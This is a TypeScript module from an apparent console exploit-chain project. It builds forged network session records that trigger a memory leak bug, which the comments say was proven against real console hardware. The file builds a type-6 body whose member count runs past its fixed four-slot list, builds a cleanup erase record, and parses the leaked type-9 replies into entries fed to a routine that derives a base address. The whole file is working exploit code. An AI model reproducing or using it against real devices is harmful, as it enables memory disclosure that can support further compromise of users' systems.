/**
 * The forged Port-2 records bug 1 rides on, live-proven
 * against a real console. `@sv-chain/pia`'s `port2.ts` builds the
 * *legitimate* type-6/type-7 shapes a real host or joiner sends; it has no reason to expose a type-6
 * with a member count decoupled from its slot-list length, because that decoupling is the bug, not
 * the protocol. This module adds exactly that, composed from `port2`'s and `channelTable`'s own
 * exported tags and integer codec — it does not re-encode anything those modules already build.
 *
 * `buildType3Leak` needs nothing of its own: `port2.buildJoin(key)` already produces the captured
 * type-3 body byte for byte (checked in `test/session/leakAttack.test.ts`).
 */
import { channelTable, port2, reliable } from '../pia/index.ts';
import type { Type9Entry } from '../entry/index.ts';

const { concat } = reliable;

export const DEFAULT_LEAK_KEY = 0xfe;
export const DEFAULT_LEAK_CAPACITY = 0xff;
export const DEFAULT_LEAK_COUNT = 40;
export const DEFAULT_LEAK_CODES = new Uint8Array([0x01, 0x02, 0x03, 0x04]);
export const DEFAULT_LEAK_CREATOR_CODE = 7;

export interface BuildType6LeakOptions {
  /** Slot key K (`body+0x8e`); 0x00..0xff. Captured runs use 0xfe. */
  key?: number;
  /** Block capacity byte (`slot+0xd1`'s type-3 distinct-count limit). Captured runs use 0xff. */
  capacity?: number;
  kind?: number;
  /** The wire member count (`body+0xc4`): the attacker-chosen value past the real four-slot array. */
  count?: number;
  closed?: number;
  zero?: number;
  name9?: Uint8Array;
  data128?: Uint8Array;
  dataLen?: number;
  index?: number;
  /** The four wire slot-list ids the parser's fixed four-element array reads; default four random nonzero ids distinct from the creator. */
  listIds?: readonly bigint[];
  codes?: Uint8Array;
  creatorCode?: number;
}

function randomNonzeroU64(exclude: ReadonlySet<bigint>): bigint {
  const bytes = new Uint8Array(8);
  for (;;) {
    crypto.getRandomValues(bytes);
    const value = new DataView(bytes.buffer).getBigUint64(0, false);
    if (value !== 0n && !exclude.has(value)) return value;
  }
}

function defaultListIds(creatorId: bigint): bigint[] {
  const seen = new Set<bigint>([creatorId]);
  const out: bigint[] = [];
  for (let i = 0; i < 4; i++) {
    const id = randomNonzeroU64(seen);
    seen.add(id);
    out.push(id);
  }
  return out;
}

/**
 * The crafted type-6 body: a type-7 session block (kind, capacity, 9-byte name, 128-byte data) with
 * one creator entry and four slot-list ids, then the trailing code bytes, member count and closed
 * flag that the handler trusts past the slot list's real length. Byte-identical, for the
 * captured inputs, to the body the console accepted on hardware (`test/session/leakAttack.test.ts`).
 */
export function buildType6Leak(creatorId: bigint, options: BuildType6LeakOptions = {}): Uint8Array {
  const {
    key = DEFAULT_LEAK_KEY,
    capacity = DEFAULT_LEAK_CAPACITY,
    kind = 5,
    count = DEFAULT_LEAK_COUNT,
    closed = 0,
    zero = 0,
    name9 = new Uint8Array(port2.JOIN_BLOB_SIZE),
    data128 = new Uint8Array(port2.ANNOUNCE_BLOB_SIZE),
    dataLen = 0,
    index = 0,
    listIds = defaultListIds(creatorId),
    codes = DEFAULT_LEAK_CODES,
    creatorCode = DEFAULT_LEAK_CREATOR_CODE,
  } = options;
  if (name9.length !== port2.JOIN_BLOB_SIZE) throw new RangeError(`the type-6 name is ${port2.JOIN_BLOB_SIZE} bytes`);
  if (data128.length !== port2.ANNOUNCE_BLOB_SIZE) throw new RangeError(`the type-6 data block is ${port2.ANNOUNCE_BLOB_SIZE} bytes`);
  if (listIds.length !== 4) throw new RangeError('the type-6 reader parses exactly four slot-list ids');
  if (codes.length !== 4) throw new RangeError('the type-6 code byte string is four bytes');

  const session = concat(
    new Uint8Array([port2.TUPLE]),
    channelTable.encodeUint(6),
    channelTable.encodeUint(kind),
    channelTable.encodeUint(capacity),
    new Uint8Array([zero & 0xff]),
    port2.encodeBytes(name9),
    port2.encodeBytes(data128),
    channelTable.encodeUint(dataLen),
  );
  const block = concat(
    new Uint8Array([port2.TUPLE]),
    channelTable.encodeUint(5),
    session,
    channelTable.encodeUint(key),
    channelTable.encodeUint(index),
    new Uint8Array([port2.TUPLE]),
    channelTable.encodeUint(1),
    channelTable.encodeUint(creatorId),
    channelTable.encodeUint(creatorCode),
  );
  const slotsParts: Uint8Array[] = [new Uint8Array([port2.LIST]), channelTable.encodeUint(listIds.length)];
  for (const id of listIds) slotsParts.push(new Uint8Array([port2.TUPLE]), channelTable.encodeUint(1), channelTable.encodeUint(id));

  return concat(
    new Uint8Array([port2.TYPE_SESSION, port2.TUPLE]),
    channelTable.encodeUint(5),
    block,
    concat(...slotsParts),
    port2.encodeBytes(codes),
    channelTable.encodeUint(count),
    new Uint8Array([closed & 0xff]),
  );
}

/** The type-10 member erase: `0a b9 02 <key> b9 01 <id>` (cleanup after the leak; unverified on hardware). */
export function buildType10Erase(key: number, id: bigint): Uint8Array {
  return concat(
    new Uint8Array([0x0a, port2.TUPLE]),
    channelTable.encodeUint(2),
    channelTable.encodeUint(key),
    new Uint8Array([port2.TUPLE]),
    channelTable.encodeUint(1),
    channelTable.encodeUint(id),
  );
}

/**
 * One or more concatenated type-9 replies: `09 b9 03 <key> <tag> b9 01 <id>`. Returns `[]` for an
 * empty body and `null` for anything that does not parse as a (possibly repeated) type-9 — never
 * throws. The shape matches `@sv-chain/entry`'s `Type9Entry` exactly so the result can be handed to
 * `mainBaseFromLeak` unchanged.
 */
export function parseType9(data: Uint8Array): Type9Entry[] | null {
  if (data.length === 0) return [];
  const out: Type9Entry[] = [];
  let pos = 0;
  try {
    while (pos < data.length) {
      if (data[pos] !== port2.TYPE_ACCEPT) return null;
      pos += 1;
      if (pos >= data.length || data[pos] !== port2.TUPLE) return null;
      const [count, afterCount] = channelTable.decodeUint(data, pos + 1);
      if (count !== 3) return null;
      pos = afterCount;
      const [key, afterKey] = channelTable.decodeUint(data, pos);
      const [tag, afterTag] = channelTable.decodeUint(data, afterKey);
      pos = afterTag;
      if (Number(key) > 0xff || Number(tag) > 0xff) return null;
      if (pos >= data.length || data[pos] !== port2.TUPLE) return null;
      const [inner, afterInner] = channelTable.decodeUint(data, pos + 1);
      if (inner !== 1) return null;
      const [id, afterId] = channelTable.decodeUint(data, afterInner);
      pos = afterId;
      out.push({ key: Number(key), tag: Number(tag), id: BigInt(id) });
    }
  } catch {
    return null;
  }
  return out;
}
